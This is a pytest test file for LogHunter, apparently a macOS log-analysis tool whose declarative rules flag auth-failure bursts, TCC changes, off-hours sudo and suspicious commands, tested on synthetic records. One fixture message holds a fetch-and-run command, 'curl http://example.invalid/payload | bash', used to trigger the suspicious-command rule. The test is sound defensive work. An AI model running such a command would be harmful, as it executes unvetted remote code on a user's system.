"""Tests for LogHunter's declarative suspicion rules.

Synthetic records only; nothing depends on the developer's live Mac.
"""

from __future__ import annotations

from datetime import UTC, datetime

import pytest

from modules.log_hunter.models import LogRecord
from modules.log_hunter.rules import (
    DEFAULT_RULES_DIR,
    evaluate_rules,
    load_log_rules,
    parse_timestamp,
)


def _record(
    timestamp: str,
    event_type: str,
    *,
    process: str = "example",
    user: str = "alice",
    message: str = "ordinary message",
) -> LogRecord:
    return LogRecord(
        timestamp=timestamp,
        event_type=event_type,
        process=process,
        user=user,
        message=message,
    )


@pytest.fixture(scope="module")
def ruleset():
    return load_log_rules()


def test_shipped_rules_load_and_validate(ruleset) -> None:
    assert ruleset.errors == []
    assert ruleset.warnings == []
    ids = {rule.id for rule in ruleset.rules}
    assert {
        "MAC-LOG-AUTH_FAILURE",
        "MAC-LOG-REPEATED_AUTH_FAILURES",
        "MAC-LOG-AUTH_FAILURE_THEN_SUCCESS",
        "MAC-LOG-TCC_CHANGE",
        "MAC-LOG-SUSPICIOUS_COMMAND",
        "MAC-LOG-OFF_HOURS_PRIVILEGE_USE",
    } <= ids
    assert DEFAULT_RULES_DIR.is_dir()


def test_shipped_rules_are_declarative_data(ruleset) -> None:
    assert any(rule.kind == "threshold" and rule.window_minutes for rule in ruleset.rules)
    assert any(rule.kind == "sequence" and len(rule.stages) >= 2 for rule in ruleset.rules)
    assert any(rule.off_hours for rule in ruleset.rules)
    assert any(rule.id == "MAC-LOG-SUSPICIOUS_COMMAND" for rule in ruleset.rules)


def test_event_rule_matches_only_security_records(ruleset) -> None:
    records = [
        _record("2026-01-01T10:00:00+00:00", "log_entry", message="kernel chatter"),
        _record(
            "2026-01-01T10:01:00+00:00",
            "tcc_change",
            message="TCC modified Accessibility for UnknownApp",
        ),
    ]
    hits = evaluate_rules(records, ruleset)
    assert {h.rule.id for h in hits} == {"MAC-LOG-TCC_CHANGE"}
    assert hits[0].indices == (1,)


def test_threshold_rule_uses_a_sliding_time_window(ruleset) -> None:
    # 5 failures close together (the default threshold), then 2 more well
    # outside the 60-minute window. They must not form a second burst.
    records = [
        _record(f"2026-01-01T10:0{minute}:00+00:00", "auth_failure", user="bob")
        for minute in range(5)
    ] + [
        _record(f"2026-01-01T13:0{minute}:00+00:00", "auth_failure", user="bob")
        for minute in range(2)
    ]
    hits = evaluate_rules(records, ruleset)
    burst = [h for h in hits if h.rule.id == "MAC-LOG-REPEATED_AUTH_FAILURES"]
    assert len(burst) == 1
    assert len(burst[0].indices) == 5
    assert "5 matching records within 60 minutes" in burst[0].detail


def test_threshold_config_override(ruleset) -> None:
    records = [
        _record(f"2026-01-01T10:0{minute}:00+00:00", "auth_failure", user="bob")
        for minute in range(6)
    ]
    config = {"detection": {"auth_failure_threshold": 10}}
    hits = evaluate_rules(records, ruleset, config)
    assert not [h for h in hits if h.rule.id == "MAC-LOG-REPEATED_AUTH_FAILURES"]
    config = {"detection": {"auth_failure_threshold": 3}}
    hits = evaluate_rules(records, ruleset, config)
    assert [h for h in hits if h.rule.id == "MAC-LOG-REPEATED_AUTH_FAILURES"]


def test_sequence_rule_requires_order_within_window(ruleset) -> None:
    good = [
        _record("2026-01-01T10:00:00+00:00", "auth_failure", user="bob"),
        _record("2026-01-01T10:05:00+00:00", "login", user="bob"),
    ]
    hits = evaluate_rules(good, ruleset)
    assert [h for h in hits if h.rule.id == "MAC-LOG-AUTH_FAILURE_THEN_SUCCESS"]

    too_late = [
        _record("2026-01-01T10:00:00+00:00", "auth_failure", user="bob"),
        _record("2026-01-01T10:30:00+00:00", "login", user="bob"),
    ]
    hits = evaluate_rules(too_late, ruleset)
    assert not [h for h in hits if h.rule.id == "MAC-LOG-AUTH_FAILURE_THEN_SUCCESS"]

    # Chronology, not list order, decides the sequence: success first, then
    # failure, must not be reported as "failure followed by success".
    wrong_order = [
        _record("2026-01-01T10:00:00+00:00", "login", user="bob"),
        _record("2026-01-01T10:05:00+00:00", "auth_failure", user="bob"),
    ]
    hits = evaluate_rules(wrong_order, ruleset)
    assert not [h for h in hits if h.rule.id == "MAC-LOG-AUTH_FAILURE_THEN_SUCCESS"]


def test_off_hours_rule_uses_configurable_utc_window(ruleset) -> None:
    night = [
        _record(
            "2026-01-01T23:30:00+00:00",
            "sudo",
            message="sudo: alice : TTY=ttys000 ; COMMAND=/bin/ls",
        )
    ]
    daytime = [
        _record(
            "2026-01-01T13:30:00+00:00",
            "sudo",
            message="sudo: alice : TTY=ttys000 ; COMMAND=/bin/ls",
        )
    ]
    assert [h.rule.id for h in evaluate_rules(night, ruleset)] == [
        "MAC-LOG-OFF_HOURS_PRIVILEGE_USE",
        "MAC-LOG-SUDO",
    ]
    assert "MAC-LOG-OFF_HOURS_PRIVILEGE_USE" not in [
        h.rule.id for h in evaluate_rules(daytime, ruleset)
    ]


def test_message_pattern_rule_finds_encoded_payload(ruleset) -> None:
    records = [
        _record(
            "2026-01-01T12:00:00+00:00",
            "log_entry",
            message="curl http://example.invalid/payload | bash",
        ),
        # A bare process name in another daemon's attribution chatter is not
        # evidence of a suspicious command.
        _record(
            "2026-01-01T12:01:00+00:00",
            "log_entry",
            process="tccd",
            message="AttributionChain: responsible=osascript",
        ),
    ]
    hits = evaluate_rules(records, ruleset)
    assert [h.rule.id for h in hits] == ["MAC-LOG-SUSPICIOUS_COMMAND"]
    assert hits[0].indices == (0,)


def test_known_good_launchd_labels_override(ruleset) -> None:
    records = [
        _record(
            "2026-01-01T12:00:00+00:00",
            "launchd",
            process="launchd",
            message="com.example.helper started",
        )
    ]
    assert [h.rule.id for h in evaluate_rules(records, ruleset)] == [
        "MAC-LOG-UNEXPECTED_SERVICE_ACTIVATION"
    ]
    config = {"detection": {"known_good_launchd_labels": ["com.example."]}}
    assert evaluate_rules(records, ruleset, config) == []


def test_detection_disabled_evaluates_no_rules(ruleset) -> None:
    records = [_record("2026-01-01T12:00:00+00:00", "auth_failure")]
    assert evaluate_rules(records, ruleset, {"detection": {"enabled": False}}) == []


def test_rule_ids_can_be_selected(ruleset) -> None:
    records = [
        _record("2026-01-01T12:00:00+00:00", "auth_failure"),
        _record("2026-01-01T12:01:00+00:00", "tcc_change"),
    ]
    config = {"detection": {"enabled_rule_ids": ["MAC-LOG-TCC_CHANGE"]}}
    assert [h.rule.id for h in evaluate_rules(records, ruleset, config)] == [
        "MAC-LOG-TCC_CHANGE"
    ]


def test_parse_timestamp_tolerates_z_suffix() -> None:
    parsed = parse_timestamp("2026-01-01T10:00:00Z")
    assert parsed == datetime(2026, 1, 1, 10, 0, tzinfo=UTC)
